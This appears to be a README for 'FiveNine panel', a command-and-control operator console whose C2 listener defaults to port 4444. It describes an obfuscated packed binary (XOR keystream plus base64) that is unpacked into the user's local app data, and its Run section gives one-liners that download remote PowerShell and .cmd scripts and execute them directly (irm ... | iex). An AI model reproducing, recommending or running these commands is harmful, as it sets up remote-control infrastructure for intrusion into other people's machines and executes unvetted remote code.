# FiveNine panel

Operator console for FiveNine (Rust/egui GUI + built-in web panel on the second port).
Packed (XOR+SHA256 keystream, base64) binary lives in Release assets: `FiveNine.exe.x`.
The launcher unpacks it to `%LOCALAPPDATA%\FiveNine\` where `panel.db`, `panel_settings.txt`
and `panel_lock.txt` are kept. No operator data is stored in this repo.

## Run

```powershell
irm https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-panel/main/p.ps1 | iex
```

or with explicit ports (C2 listener, web panel):

```powershell
irm https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-panel/main/panel.cmd -OutFile panel.cmd; .\panel.cmd 4444 8080
```

Default args: `4444 8080`. Env overrides: `FIVENINE_PORT`, `FIVENINE_WEB`.
